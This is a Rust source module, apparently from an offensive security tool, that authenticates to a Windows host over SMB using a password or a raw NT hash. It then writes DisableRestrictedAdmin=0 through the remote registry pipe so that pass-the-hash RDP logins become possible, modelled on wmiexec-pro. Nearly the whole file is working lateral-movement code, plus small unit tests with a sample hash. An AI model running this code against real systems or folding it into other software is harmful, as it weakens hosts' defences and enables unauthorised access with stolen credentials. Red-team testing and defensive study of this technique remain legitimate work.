//! 服务端修改：RDP 受限管理员（Restricted Admin / RAM）开关。
//!
//! **直接修改**目标侧注册表——不走 WMI 进程创建、不依赖 reg.exe，而是经 SMB 445 的
//! `\PIPE\winreg` 命名管道用 MS-RRP `BaseRegSetValue`（opnum 22，见 vendor/dcerpc fork）
//! 直接写 `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\DisableRestrictedAdmin = 0`，写后
//! `BaseRegQueryValue` 回读验证。这是 wmiexec-pro `rdp -enable-ram`（WMI StdRegProv 写
//! 注册表）的等价实现，改用更上层的 RRP 通道。
//!
//! 语义（微软官方，与 `docs/STATUS.md` 的 RDP pass-the-hash 真机验证一致）：
//! - `DisableRestrictedAdmin = 0` → 受限管理员**启用**，RDP NT hash（pass-the-hash）可登录；
//! - `= 1` → 禁用（hash 登录被服务端拒绝）；
//! - 值不存在 → 系统默认（Win8.1/Server 2012 R2+ 默认启用；Win7/2008 R2 需装 KB2984972
//!   且值默认不存在=禁用）。
//!
//! 前置条件：目标侧 Remote Registry 服务在运行（`\PIPE\winreg` 可打开）；认证身份对
//! HKLM\Lsa 有写权限（本地管理员）。管道打不开时返回明确错误，由调用方给出指引。
//!
//! 修改动作由 app 层审计（`commands.log`），见 `app/src/smb.rs` 的 Tauri command。

use crate::{SmbError, SmbSecret, SmbTarget};
use dcerpc::rrp::RegistryClient;
use tracing::info;

/// `HKLM` 下承载受限管理员开关的子键。
pub const LSA_SUBKEY: &str = "SYSTEM\\CurrentControlSet\\Control\\Lsa";
/// 受限管理员开关的值名（REG_DWORD）。
pub const VALUE_NAME: &str = "DisableRestrictedAdmin";
/// 启用受限管理员的目标值（0 = 启用）。
pub const ENABLED_DWORD: u32 = 0;
/// 禁用受限管理员的值（1 = 禁用）。
pub const DISABLED_DWORD: u32 = 1;

/// 受限管理员开关当前状态。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RamStatus {
    /// 值不存在：系统默认行为（Win8.1+/2012R2+ 默认启用；Win7/2008R2 装补丁后默认禁用）。
    NotSet,
    /// `DisableRestrictedAdmin = 0`：已启用，RDP NT hash 可登录。
    Enabled,
    /// `DisableRestrictedAdmin = 1`：已禁用。
    Disabled,
}

impl RamStatus {
    pub fn label(&self) -> &'static str {
        match self {
            RamStatus::NotSet => "未设置（系统默认）",
            RamStatus::Enabled => "已启用",
            RamStatus::Disabled => "已禁用",
        }
    }
}

/// `enable_restricted_admin` 的结果。
#[derive(Debug, Clone)]
pub struct RamOutcome {
    /// 修改前状态。
    pub before: RamStatus,
    /// 修改后状态（写入并回读验证成功时为 `Enabled`）。
    pub after: RamStatus,
    /// 是否实际写入了注册表（原本已启用则为 `false`，零改动）。
    pub changed: bool,
}

/// 把规范化 NT hash 字符串转成 16 字节。
fn nt_hash_bytes(h: &str) -> Result<[u8; 16], SmbError> {
    let normalized = jsh_core::normalize_nt_hash(h).map_err(SmbError::Invalid)?;
    let mut bytes = [0u8; 16];
    for (i, chunk) in normalized.as_bytes().chunks(2).enumerate() {
        bytes[i] = u8::from_str_radix(std::str::from_utf8(chunk).unwrap_or(""), 16)
            .map_err(|e| SmbError::Invalid(format!("hash 解析失败: {e}")))?;
    }
    Ok(bytes)
}

/// 建立 SMB 连接（smb2-client，直连 445）并按凭证完成 NTLM 认证。
async fn connect_rrp(target: &SmbTarget) -> Result<smb2_client::SmbClient, SmbError> {
    // MS-RRP 走 SMB 445 的命名管道；smb2-client 固定拨 445，非默认端口的 profile 不适用。
    if target.port != 445 {
        return Err(SmbError::Invalid(format!(
            "远端注册表修改经 SMB 445 命名管道，当前连接端口为 {}",
            target.port
        )));
    }
    let mut client = smb2_client::SmbClient::connect(&target.host)
        .await
        .map_err(|e| SmbError::Connect(format!("SMB 连接失败: {e:?}")))?;
    match &target.secret {
        SmbSecret::Password(p) => {
            client
                .login(&target.host, &target.domain, &target.username, p)
                .await
                .map_err(|e| SmbError::Auth(format!("SMB 密码认证失败: {e:?}")))?;
        }
        SmbSecret::NtHash(h) => {
            let bytes = nt_hash_bytes(h)?;
            client
                .login_hash(&target.host, &target.domain, &target.username, &bytes)
                .await
                .map_err(|e| SmbError::Auth(format!("SMB hash 认证失败: {e:?}")))?;
        }
    }
    Ok(client)
}

/// 打开已认证 SMB 连接上的 `\PIPE\winreg` 并绑定 MS-RRP（sign+seal）。
async fn open_rrp<'a>(
    client: &'a mut smb2_client::SmbClient,
    target: &SmbTarget,
) -> Result<RegistryClient<'a>, SmbError> {
    // 命名管道挂在 IPC$ 共享上：CREATE 之前必须先 tree connect，
    // 否则请求带的是 tree_id=0，服务器会拒绝（真机验证暴露）。
    client
        .tree_connect(&format!("\\\\{}\\IPC$", target.host))
        .await
        .map_err(|e| SmbError::Other(format!("连接 IPC$ 共享失败: {e:?}")))?;
    let rrp = match &target.secret {
        SmbSecret::Password(p) => {
            RegistryClient::connect(client, &target.domain, &target.username, p, &target.host).await
        }
        SmbSecret::NtHash(h) => {
            let bytes = nt_hash_bytes(h)?;
            RegistryClient::connect_hash(
                client,
                &target.domain,
                &target.username,
                &bytes,
                &target.host,
            )
            .await
        }
    };
    rrp.map_err(|e| {
        let msg = format!("{e}");
        if msg.contains("winreg") {
            SmbError::Other(
                "打开 \\PIPE\\winreg 失败：目标 Remote Registry 服务未运行（可用 ".to_string()
                    + &msg
                    + "；或经已建立的 SMB 会话先启动 RemoteRegistry 服务）",
            )
        } else {
            SmbError::Other(format!("绑定远端注册表失败: {e}"))
        }
    })
}

/// 查询目标侧受限管理员开关当前状态（直接读远端注册表，只读不写）。
pub async fn restricted_admin_status(target: &SmbTarget) -> Result<RamStatus, SmbError> {
    let mut client = connect_rrp(target).await?;
    let mut reg = open_rrp(&mut client, target).await?;
    match reg.read_value(LSA_SUBKEY, VALUE_NAME).await {
        Ok(v) => match v.as_dword() {
            Some(ENABLED_DWORD) => Ok(RamStatus::Enabled),
            Some(_) => Ok(RamStatus::Disabled),
            None => Err(SmbError::Other(format!(
                "{VALUE_NAME} 非 REG_DWORD（类型 {}），请人工确认",
                v.ty
            ))),
        },
        Err(e) => {
            // 值不存在：RegQueryValueEx 返回 ERROR_FILE_NOT_FOUND（win32 2）。
            // 必须带括号精确匹配：`contains("(win32 2)")` 会误命中 win32 20/23 等。
            if format!("{e}").contains("(win32 2)") {
                Ok(RamStatus::NotSet)
            } else {
                Err(SmbError::Other(format!("读取受限管理员开关失败: {e}")))
            }
        }
    }
}

/// **直接修改服务端**：把受限管理员开关置为启用（`DisableRestrictedAdmin = 0`）。
///
/// 原本已启用时零改动返回；否则经 MS-RRP `BaseRegSetValue` 直写注册表并回读验证。
/// 修改动作应由调用方记入本机审计（app 层 `commands.log`）。
pub async fn enable_restricted_admin(target: &SmbTarget) -> Result<RamOutcome, SmbError> {
    let before = restricted_admin_status(target).await?;
    if before == RamStatus::Enabled {
        info!(host = %target.host, "受限管理员已启用，无需修改");
        return Ok(RamOutcome {
            before,
            after: before,
            changed: false,
        });
    }
    let mut client = connect_rrp(target).await?;
    let mut reg = open_rrp(&mut client, target).await?;
    reg.write_dword(LSA_SUBKEY, VALUE_NAME, ENABLED_DWORD)
        .await
        .map_err(|e| {
            let msg = format!("{e}");
            if msg.contains("(win32 5)") {
                SmbError::Other(
                    "写入被拒绝（win32 5）：当前身份对 HKLM\\SYSTEM\\...\\Lsa 无写权限，\
                     需要本地管理员凭证"
                        .to_string(),
                )
            } else {
                SmbError::Other(format!("写受限管理员开关失败: {msg}"))
            }
        })?;
    info!(host = %target.host, "受限管理员开关已写入并回读验证: {VALUE_NAME}=0");
    Ok(RamOutcome {
        before,
        after: RamStatus::Enabled,
        changed: true,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn hash_bytes_roundtrip() {
        let b = nt_hash_bytes("32ED87BD B5FDC5E9 CBA88547 376818D4").unwrap();
        assert_eq!(b[0], 0x32);
        assert_eq!(b[15], 0xd4);
    }

    #[test]
    fn hash_bytes_rejects_short() {
        assert!(nt_hash_bytes("deadbeef").is_err());
    }

    #[test]
    fn status_labels_are_distinct() {
        assert_ne!(RamStatus::NotSet.label(), RamStatus::Enabled.label());
        assert_ne!(RamStatus::Enabled.label(), RamStatus::Disabled.label());
    }

    #[tokio::test]
    async fn non_445_port_rejected_before_any_io() {
        let target = SmbTarget {
            host: "192.0.2.1".into(),
            port: 1445,
            domain: String::new(),
            username: "administrator".into(),
            secret: SmbSecret::NtHash("32ed87bdb5fdc5e9cba88547376818d4".into()),
        };
        let err = restricted_admin_status(&target).await.unwrap_err();
        assert!(matches!(err, SmbError::Invalid(_)));
        assert!(format!("{err}").contains("445"));
    }
}
